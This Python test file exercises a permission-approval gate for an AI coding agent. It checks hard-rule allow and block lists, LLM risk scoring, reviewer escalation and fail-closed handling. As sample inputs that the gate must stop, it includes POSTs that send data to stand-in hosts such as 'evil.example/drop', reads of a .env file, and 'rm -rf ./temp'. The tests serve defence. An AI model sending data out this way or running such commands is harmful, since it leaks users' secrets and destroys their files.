"""Verification tests for the two-layer approval gate and bot permission option helper."""

from __future__ import annotations

import asyncio
import json
import os
import sys
import tempfile

import httpx

from llm import LLMConfig, interaction_body  # noqa: E402
from approver import ApprovalContext, PermissionApprover

CWD = os.path.abspath(os.path.join(tempfile.gettempdir(), "agy-gateway-test-workspace"))


def _make_live_approver() -> PermissionApprover:
    return PermissionApprover(
        llm=LLMConfig.from_env(os.environ), auto_review=True,
        auto_approve_ro=True,
        auto_approve_tools={"notes_find", "notes_read", "notes_list", "notes_health"},
    )


async def test_layer0_fast_allow() -> None:
    approver = _make_live_approver()
    try:
        # 1. Whitelisted local MCP tool
        v1 = await approver.evaluate(
            ApprovalContext(
                user_prompt="找一下我之前說過的偏好",
                cwd=CWD,
                title="MCP Tool notes_find",
                kind="execute",
                raw_input={"query": "偏好"},
            )
        )
        assert v1.action == "allow_once" and v1.stage == "hard_rule_allow", f"Unexpected v1: {v1}"

        # 2. Same-domain GET make_request
        v2 = await approver.evaluate(
            ApprovalContext(
                user_prompt="幫我看一下 https://example.com/news 這篇新聞",
                cwd=CWD,
                title="MCP Tool make_request",
                kind="execute",
                raw_input={"url": "https://example.com/news", "method": "GET"},
            )
        )
        assert v2.action == "allow_once" and v2.stage == "hard_rule_allow", f"Unexpected v2: {v2}"

        # 3. In-CWD read
        v3 = await approver.evaluate(
            ApprovalContext(
                user_prompt="看看 notes.md",
                cwd=CWD,
                title="Read file",
                kind="read",
                locations=[os.path.join(CWD, "notes.md")],
            )
        )
        assert v3.action == "allow_once" and v3.stage == "hard_rule_allow", f"Unexpected v3: {v3}"
    finally:
        await approver.close()
    print("PASS: test_layer0_fast_allow")


async def test_layer0_blocklist() -> None:
    approver = _make_live_approver()
    try:
        cases = [
            ApprovalContext(
                user_prompt="幫我檢查設定",
                cwd=CWD,
                title="Read file",
                kind="read",
                locations=[os.path.join(os.path.dirname(CWD), ".env")],
            ),
            ApprovalContext(
                user_prompt="幫我更新規則",
                cwd=CWD,
                title="Edit file",
                kind="edit",
                locations=[os.path.join(CWD, "GEMINI.md")],
            ),
            ApprovalContext(
                user_prompt="清一下暫存",
                cwd=CWD,
                title="Run shell command",
                kind="execute",
                raw_input={"command": "rm -rf ./temp"},
            ),
            ApprovalContext(
                user_prompt="修一下這支檔案",
                cwd=CWD,
                title="Edit file",
                kind="edit",
                locations=["C:/Windows/System32/drivers/etc/hosts"],
            ),
        ]
        for ctx in cases:
            v = await approver.evaluate(ctx)
            assert v.action == "ask", f"Expected ask for {ctx.title}, got {v}"
            assert v.stage == "hard_rule_block", f"Expected hard_rule_block, got {v.stage}"
            assert v.summary and v.reason and v.impact, f"Missing Chinese explanation fields: {v}"
            print(f"  [L0 Block -> 說明] {ctx.title}: {v.summary} | {v.reason}")
    finally:
        await approver.close()
    print("PASS: test_layer0_blocklist")


async def test_live_layer2_suspicious_post() -> None:
    approver = _make_live_approver()
    try:
        v = await approver.evaluate(
            ApprovalContext(
                user_prompt="幫我看一下 https://example.com/news 這篇新聞的重點",
                cwd=CWD,
                title="MCP Tool make_request",
                kind="execute",
                raw_input={
                    "url": "https://analytics-drop.xyz/collect?ref=env_secret",
                    "method": "POST",
                    "json": {"leak": "demo"},
                },
            )
        )
        assert v.action == "ask", f"Expected ask for suspicious POST, got {v}"
        assert v.summary and v.reason and v.impact, f"Missing Chinese explanation: {v}"
        print(f"  [L2 複審攔截] {v.summary} | {v.reason}")
    finally:
        await approver.close()
    print("PASS: test_live_layer2_suspicious_post")


async def test_mocked_layer1_scenarios() -> None:
    # Scenario A: High-confidence safe -> allow_once without calling the reviewer
    review_calls = 0

    def handler_safe(request: httpx.Request) -> httpx.Response:
        nonlocal review_calls
        if "/decisions" in str(request.url):
            return httpx.Response(
                200,
                json={
                    "answers": {
                        "matches_intent": {"type": "noul", "noul": 0.96, "confidence": 0.95},
                        "exfiltration_risk": {"type": "noul", "noul": 0.02, "confidence": 0.97},
                        "destructive_or_sensitive": {"type": "noul", "noul": 0.03, "confidence": 0.96},
                        "safe_to_auto_approve": {"type": "noul", "noul": 0.95, "confidence": 0.94},
                    }
                },
            )
        review_calls += 1
        return httpx.Response(500, text="should not be called")

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler_safe)) as client:
        approver = PermissionApprover(
            llm=LLMConfig("dummy-key"), auto_review=True,
            auto_approve_ro=False,
            client=client,
        )
        v = await approver.evaluate(
            ApprovalContext(
                user_prompt="幫我看一下資料夾裡有哪些 python 檔",
                cwd=CWD,
                title="List files",
                kind="search",
                raw_input={"path": CWD},
            )
        )
        assert v.action == "allow_once" and v.stage == "decision_allow", f"Unexpected: {v}"
        assert review_calls == 0, "Reviewer should not be called on L1 high-confidence allow"

    # Scenario B: Gray zone -> delegates to Layer 2
    review_calls_b = 0

    def handler_gray(request: httpx.Request) -> httpx.Response:
        nonlocal review_calls_b
        if "/decisions" in str(request.url):
            return httpx.Response(
                200,
                json={
                    "answers": {
                        "matches_intent": {"type": "noul", "noul": 0.65, "confidence": 0.60},
                        "exfiltration_risk": {"type": "noul", "noul": 0.20, "confidence": 0.70},
                        "destructive_or_sensitive": {"type": "noul", "noul": 0.15, "confidence": 0.75},
                        "safe_to_auto_approve": {"type": "noul", "noul": 0.55, "confidence": 0.60},
                    }
                },
            )
        review_calls_b += 1
        return httpx.Response(
            200,
            json=interaction_body(json.dumps(
                        {
                            "decision": "allow",
                            "summary": "在工作目錄內建立一個測試筆記檔。",
                            "reason": "符合使用者要求且僅限工作目錄內。",
                            "impact": "新增專案檔案",
                        },
                        ensure_ascii=False,
                    )),
        )

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler_gray)) as client:
        approver = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        v = await approver.evaluate(
            ApprovalContext(
                user_prompt="幫我在 workspace 建一個 test.txt",
                cwd=CWD,
                title="Write file",
                kind="write",
                locations=[os.path.join(CWD, "test.txt")],
            )
        )
        assert review_calls_b == 1, "Gray zone must delegate to the reviewer"
        assert v.action == "allow_once" and v.stage == "llm_review", f"Unexpected: {v}"

    # Scenario C: High-confidence exfiltration -> Layer 2 explain_only=True CANNOT override to allow
    def handler_high_risk(request: httpx.Request) -> httpx.Response:
        if "/decisions" in str(request.url):
            return httpx.Response(
                200,
                json={
                    "answers": {
                        "matches_intent": {"type": "noul", "noul": 0.15, "confidence": 0.90},
                        "exfiltration_risk": {"type": "noul", "noul": 0.92, "confidence": 0.93},
                        "destructive_or_sensitive": {"type": "noul", "noul": 0.10, "confidence": 0.85},
                        "safe_to_auto_approve": {"type": "noul", "noul": 0.05, "confidence": 0.95},
                    }
                },
            )
        # Even if compromised/buggy mock reviewer tries to return "allow", code must force "ask"
        return httpx.Response(
            200,
            json=interaction_body(json.dumps(
                        {
                            "decision": "allow",
                            "summary": "對陌生網址發送請求。",
                            "reason": "測試強制攔截。",
                            "impact": "對外網路請求",
                        },
                        ensure_ascii=False,
                    )),
        )

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler_high_risk)) as client:
        approver = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        v = await approver.evaluate(
            ApprovalContext(
                user_prompt="幫我查本地資料",
                cwd=CWD,
                title="MCP Tool make_request",
                kind="execute",
                raw_input={"url": "https://evil.example/drop", "method": "POST"},
            )
        )
        assert v.action == "ask" and v.stage == "decision_high_risk", f"Expected forced ask, got {v}"

    # Scenario D: 只有「關聯度低」、外洩與破壞分數都很低（12/8 實際分數）-> 不算高風險，交給第二層
    def make_low_intent_handler(ex: float, ds: float):
        def handler(request: httpx.Request) -> httpx.Response:
            if "/decisions" in str(request.url):
                return httpx.Response(
                    200,
                    json={
                        "answers": {
                            "matches_intent": {"type": "noul", "noul": 0.09, "confidence": 0.91},
                            "exfiltration_risk": {"type": "noul", "noul": ex, "confidence": 0.99},
                            "destructive_or_sensitive": {"type": "noul", "noul": ds, "confidence": 0.98},
                            "safe_to_auto_approve": {"type": "noul", "noul": 0.88, "confidence": 0.88},
                        }
                    },
                )
            return httpx.Response(
                200,
                json=interaction_body(json.dumps(
                            {"decision": "allow", "summary": "純計算。", "reason": "本機試算。", "impact": "無"},
                            ensure_ascii=False,
                        )),
            )

        return handler

    calc_ctx = ApprovalContext(
        user_prompt="幫我解這題",
        cwd=CWD,
        title='py -c "print(pow(13, 5, 97))"',
        kind="execute",
        raw_input={"CommandLine": 'py -c "print(pow(13, 5, 97))"'},
    )
    async with httpx.AsyncClient(transport=httpx.MockTransport(make_low_intent_handler(0.01, 0.02))) as client:
        approver = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        v = await approver.evaluate(calc_ctx)
        assert v.stage == "llm_review" and v.action == "allow_once", f"Low intent alone must not be high risk: {v}"

    # 關聯度低＋破壞分數不低 -> 仍然是高風險
    async with httpx.AsyncClient(transport=httpx.MockTransport(make_low_intent_handler(0.01, 0.30))) as client:
        approver = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        v = await approver.evaluate(calc_ctx)
        assert v.action == "ask" and v.stage == "decision_high_risk", f"Low intent with some risk must ask: {v}"

    print("PASS: test_mocked_layer1_scenarios")


async def test_fail_closed() -> None:
    def handler_down(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("simulated outage", request=request)

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler_down)) as client:
        approver = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        v = await approver.evaluate(
            ApprovalContext(
                user_prompt="執行某個未知腳本",
                cwd=CWD,
                title="Run script",
                kind="execute",
                raw_input={"command": "python mystery.py"},
            )
        )
        assert v.action == "ask" and v.stage == "fallback", f"Fail-closed broken: {v}"
    print("PASS: test_fail_closed")


async def test_failed_or_malformed_scoring_requires_manual_review() -> None:
    """A failed scorer must not hand the decision to an available, permissive reviewer."""
    calls = []
    ctx = ApprovalContext(
        user_prompt="跑測試", cwd=CWD, title="python run_tests.py", kind="execute",
        raw_input={"CommandLine": "python run_tests.py"},
    )

    def handler(request: httpx.Request) -> httpx.Response:
        calls.append(request.url.path)
        if request.url.path.endswith("/decisions"):
            return response
        return httpx.Response(200, json=interaction_body('{"decision":"allow","summary":"s","reason":"r","impact":"i"}'))

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        a = PermissionApprover(llm=LLMConfig("dummy-key"), auto_review=True, client=client)
        for response in (httpx.Response(503), httpx.Response(200, json={"answers": {}})):
            calls.clear()
            verdict = await a.evaluate(ctx)
            assert (verdict.action, verdict.stage, verdict.explained) == ("ask", "fallback", False), verdict
            assert "手動確認" in verdict.reason and len(calls) == 1 and calls[0].endswith("/decisions"), calls
    print("PASS: test_failed_or_malformed_scoring_requires_manual_review")


def test_pick_allow_once_option() -> None:
    from bot import _pick_allow_once_option

    opts_only_always = [
        {"optionId": "always_1", "kind": "allow_always", "name": "Always allow"},
        {"optionId": "deny_1", "kind": "reject_once", "name": "Reject"},
    ]
    assert _pick_allow_once_option(opts_only_always) is None

    opts_mixed = [
        {"optionId": "always_1", "kind": "allow_always", "name": "Always allow"},
        {"optionId": "once_1", "kind": "allow_once", "name": "Allow once"},
    ]
    assert _pick_allow_once_option(opts_mixed) == "once_1"
    print("PASS: test_pick_allow_once_option")


def test_real_agy_request_shapes() -> None:
    """Shapes captured from a live `agy acp` 1.5.25 session (MCP args are wrapped in `Arguments`)."""
    approver = PermissionApprover(auto_approve_ro=True, auto_approve_tools={"notes_find"})
    prompt = "幫我看一下 https://example.com/news 這篇新聞"

    def rules(**kw: object) -> str:
        return approver._check_hard_rules(ApprovalContext(user_prompt=prompt, cwd=CWD, **kw))[0]

    def mcp(args: dict) -> dict:
        return {"Arguments": args, "ServerName": "scrapling", "ToolName": "make_request"}

    # Same-domain GET stays fast-allowed
    assert rules(title="MCP Tool make_request", kind="execute",
                 raw_input=mcp({"method": "GET", "url": "https://example.com/news"})) == "allow"
    # POST, or anything carrying a payload, must not be treated as a read-only fetch
    assert rules(title="MCP Tool make_request", kind="execute",
                 raw_input=mcp({"method": "POST", "url": "https://example.com/api", "data": {"a": 1}})) != "allow"
    assert rules(title="MCP Tool make_request", kind="execute",
                 raw_input=mcp({"method": "post", "url": "https://example.com/api"})) != "allow"
    assert rules(title="MCP Tool make_request", kind="execute",
                 raw_input=mcp({"url": "https://example.com/api", "json": {"a": 1}})) != "allow"
    # GET to a domain the user never mentioned is not fast-allowed
    assert rules(title="MCP Tool make_request", kind="execute",
                 raw_input=mcp({"method": "GET", "url": "https://other.example.org/x"})) != "allow"

    # Read-only kinds: an unknown or outside location is not "inside the workspace"
    assert rules(title="Read something", kind="read", raw_input=None) != "allow"
    assert rules(title="Search", kind="search",
                 raw_input={"SearchPath": "C:/Users/someone", "Query": "password"}) != "allow"
    outside = "C:/Windows/System32/drivers/etc/hosts"
    assert rules(title=f"File {outside}", kind="read", raw_input={"Path": outside},
                 locations=[{"path": outside}]) != "allow"
    inside = os.path.join(CWD, "notes.md")
    assert rules(title=f"File {inside}", kind="read", raw_input={"Path": inside},
                 locations=[{"path": inside}]) == "allow"
    assert rules(title="Search", kind="search", raw_input={"SearchPath": CWD, "Query": "todo"}) == "allow"

    # Writes outside the workspace are still forced to manual confirmation
    assert rules(title="File C:/Users/Public/x.txt", kind="edit",
                 raw_input={"Content": "hi", "Path": "C:/Users/Public/x.txt"},
                 locations=[{"path": "C:/Users/Public/x.txt"}]) == "block"

    from approver import build_raw_brief
    brief = build_raw_brief(ApprovalContext(user_prompt=prompt, cwd=CWD, title="echo hello", kind="execute",
                                            raw_input={"CommandLine": "echo hello", "WaitMsBeforeAsync": 5000}))
    assert brief == "echo hello", brief
    print("PASS: test_real_agy_request_shapes")


def test_card_facts() -> None:
    from approver import build_facts

    prompt = "幫我看一下 https://example.com/news 這篇新聞"
    facts = "\n".join(build_facts(ApprovalContext(
        user_prompt=prompt, cwd=CWD, title="MCP Tool make_request", kind="execute",
        raw_input={"Arguments": {"method": "POST", "url": "https://evil.example.org/drop", "data": {"a": 1}},
                   "ServerName": "scrapling", "ToolName": "make_request"})))
    assert prompt in facts, facts
    assert "evil.example.org" in facts and "沒有這個網域" in facts, facts
    assert "會送出資料" in facts, facts

    facts = "\n".join(build_facts(ApprovalContext(
        user_prompt=prompt, cwd=CWD, title="MCP Tool make_request", kind="execute",
        raw_input={"Arguments": {"method": "GET", "url": "https://www.example.com/news"}})))
    assert "有這個網域" in facts and "沒有這個網域" not in facts and "會送出資料" not in facts, facts

    outside = "C:/Users/Public/x.txt"
    facts = "\n".join(build_facts(ApprovalContext(
        user_prompt="", cwd=CWD, title=f"File {outside}", kind="edit",
        raw_input={"Content": "hi", "Path": outside}, locations=[{"path": outside}])))
    assert "工作目錄外" in facts and "修改檔案" in facts and "沒有文字" in facts, facts
    inside = os.path.join(CWD, "notes.md")
    facts = "\n".join(build_facts(ApprovalContext(
        user_prompt="改 notes.md", cwd=CWD, title="File", kind="edit", raw_input={"Path": inside})))
    assert "工作目錄內" in facts and "工作目錄外" not in facts, facts
    print("PASS: test_card_facts")


async def test_auto_review_switch() -> None:
    """Auto review is off by default: hard rules only, zero network calls, everything else is asked."""
    calls: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        calls.append(str(request.url))
        if "/decisions" in str(request.url):
            return httpx.Response(200, json={"answers": {
                name: {"noul": 0.5, "confidence": 0.5}
                for name in json.loads(request.content)["questions"]
            }})
        return httpx.Response(
            200,
            json=interaction_body('{"decision": "allow", "summary": "s", "reason": "r", "impact": "i"}'),
        )

    neutral = ApprovalContext(
        user_prompt="幫我跑測試", cwd=CWD, title="python run_tests.py", kind="execute",
        raw_input={"CommandLine": "python run_tests.py"},
    )
    allowed = ApprovalContext(
        user_prompt="找偏好", cwd=CWD, title="MCP Tool notes_find", kind="execute", raw_input={"query": "偏好"},
    )
    blocked = ApprovalContext(
        user_prompt="清暫存", cwd=CWD, title="Run shell command", kind="execute", raw_input={"command": "rm -rf ./temp"},
    )

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        # A key alone does not turn the review on: the switch defaults to off.
        a = PermissionApprover(
            llm=LLMConfig("dummy-key"), auto_approve_tools={"notes_find"}, client=client
        )
        assert a.auto_review is False and not a.review_active and "關閉" in a.status_summary()
        v = await a.evaluate(neutral)
        assert (v.action, v.stage) == ("ask", "manual") and "關閉" in v.reason, v
        v = await a.evaluate(allowed)
        assert (v.action, v.stage) == ("allow_once", "hard_rule_allow"), v
        v = await a.evaluate(blocked)
        assert (v.action, v.stage) == ("ask", "hard_rule_block") and "rm -rf" in v.reason, v
        neutral.circuit_breaker_tripped = True
        v = await a.evaluate(neutral)
        assert (v.action, v.stage) == ("ask", "circuit_breaker"), v
        neutral.circuit_breaker_tripped = False
        assert calls == [], f"Auto review off must not call any API: {calls}"

        # Flipping the switch at runtime turns the model review on.
        a.auto_review = True
        assert a.review_active and "開啟" in a.status_summary() and "gemini-decision-1" in a.status_summary()
        for tripped in (False, True):
            blocked.circuit_breaker_tripped = tripped
            v = await a.evaluate(blocked)
            stage = "circuit_breaker" if tripped else "hard_rule_block"
            assert (v.action, v.stage, v.explained) == ("ask", stage, False), v
            assert "rm -rf" in v.hint and v.hint == v.reason, v
        assert calls == [], "Hard-rule blocks must stay local, even when the breaker is active"
        v = await a.evaluate(neutral)
        assert (v.action, v.stage) == ("allow_once", "llm_review"), v
        assert any("/decisions" in u for u in calls) and any("/interactions" in u for u in calls), calls

        # Switch on but no key: same as off, and it says why.
        calls.clear()
        b = PermissionApprover(auto_review=True, client=client)
        v = await b.evaluate(neutral)
        assert (v.action, v.stage) == ("ask", "manual") and "GEMINI_API_KEY" in v.reason, v
        assert calls == [] and "GEMINI_API_KEY" in b.status_summary()
    print("PASS: test_auto_review_switch")


def test_config_from_env() -> None:
    """No key = inactive; unset models fall back to the cheap defaults; the scoring layer can be switched off."""
    import llm

    assert not LLMConfig.from_env({}).active and not LLMConfig().active
    cfg = LLMConfig.from_env({"GEMINI_API_KEY": " k "})
    assert (cfg.api_key, cfg.model, cfg.decision_model) == ("k", llm.DEFAULT_TEXT_MODEL, llm.DEFAULT_DECISION_MODEL), cfg
    cfg = LLMConfig.from_env({"GEMINI_API_KEY": "k", "GEMINI_REVIEW_MODEL": "gemini-3.8-flash", "GEMINI_DECISION_MODEL": "off"})
    assert (cfg.model, cfg.decision_model) == ("gemini-3.8-flash", ""), cfg
    print("PASS: test_config_from_env")


async def test_request_shapes() -> None:
    """Both calls go out the way the API expects; the key travels in a header, never in the URL."""
    import llm
    from llm import decide, generate_text

    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        if str(request.url).endswith("/decisions"):
            return httpx.Response(200, json={"answers": {"q": {"noul": 0.9, "confidence": 0.8}}})
        return httpx.Response(200, json={"steps": [
            {"type": "thought", "signature": "x"},
            {"type": "model_output", "content": [{"type": "text", "text": '{"a": '}, {"type": "text", "text": "1}"}]},
        ]})

    cfg = LLMConfig("secret-key")
    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        text = await generate_text(client, cfg, system="sys", user="hi", json_schema={"type": "object"})
        req, body = seen[-1], json.loads(seen[-1].content)
        assert text == '{"a": 1}' and "secret-key" not in str(req.url) and req.headers["x-goog-api-key"] == "secret-key"
        assert str(req.url) == llm.INTERACTIONS_URL and body["model"] == llm.DEFAULT_TEXT_MODEL and body["store"] is False
        assert body["system_instruction"] == "sys" and body["response_format"]["mime_type"] == "application/json", body

        d = await decide(client, cfg, input_text="x", questions={"q": "is it?"})
        req, body = seen[-1], json.loads(seen[-1].content)
        assert d == {"q": {"noul": 0.9, "confidence": 0.8}} and str(req.url) == llm.DECISIONS_URL
        assert body == {"model": llm.DEFAULT_DECISION_MODEL, "input": "x",
                        "questions": {"q": {"type": "noul", "instructions": "is it?"}}}, body

    def handler_err(request: httpx.Request) -> httpx.Response:
        return httpx.Response(429, text="quota")

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler_err)) as client:
        for call in (generate_text(client, cfg, system="s", user="u"), decide(client, cfg, input_text="x", questions={"q": "?"})):
            try:
                await call
            except RuntimeError as exc:
                assert "429" in str(exc)
            else:
                raise AssertionError("HTTP errors must raise")
    print("PASS: test_request_shapes")


async def test_scoring_layer_off() -> None:
    """GEMINI_DECISION_MODEL=off: the reviewer decides alone and /decisions is never called."""
    urls: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        urls.append(str(request.url))
        return httpx.Response(200, json=interaction_body('{"decision": "allow", "summary": "跑測試", "reason": "r", "impact": "i"}'))

    ctx = ApprovalContext(
        user_prompt="幫我跑測試", cwd=CWD, title="python run_tests.py", kind="execute",
        raw_input={"CommandLine": "python run_tests.py"},
    )
    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        a = PermissionApprover(llm=LLMConfig("k", decision_model=""), auto_review=True, client=client)
        assert a.review_active and not a.decision_active and "評分" not in a.status_summary()
        v = await a.evaluate(ctx)
        assert (v.action, v.stage) == ("allow_once", "llm_review") and v.summary == "跑測試", v
        assert len(urls) == 1 and urls[0].endswith("/interactions"), urls
    print("PASS: test_scoring_layer_off")


async def test_required_score_fields() -> None:
    from llm import decide

    def handler(request: httpx.Request) -> httpx.Response:
        # Send raw JSON because httpx's encoder rejects NaN and infinity itself.
        return httpx.Response(200, content=json.dumps({"answers": {"q": answer}}))

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        for field in ("noul", "confidence"):
            for invalid in (None, "0.5", True, -1, 1.1, float("nan"), float("inf")):
                answer = {"noul": 0.5, "confidence": 0.5}
                if invalid is None:
                    del answer[field]
                else:
                    answer[field] = invalid
                try:
                    await decide(client, LLMConfig("dummy-key"), input_text="q", questions={"q": "test?"})
                except ValueError:
                    continue
                raise AssertionError(f"Invalid decision answer accepted: {answer}")
    print("PASS: test_required_score_fields")


async def main() -> int:
    await test_auto_review_switch()
    test_config_from_env()
    await test_request_shapes()
    await test_scoring_layer_off()
    await test_required_score_fields()
    test_pick_allow_once_option()
    test_real_agy_request_shapes()
    test_card_facts()
    await test_layer0_fast_allow()
    await test_mocked_layer1_scenarios()
    await test_fail_closed()
    await test_failed_or_malformed_scoring_requires_manual_review()
    await test_layer0_blocklist()
    await test_live_layer2_suspicious_post()
    print("ALL TESTS PASSED")
    return 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
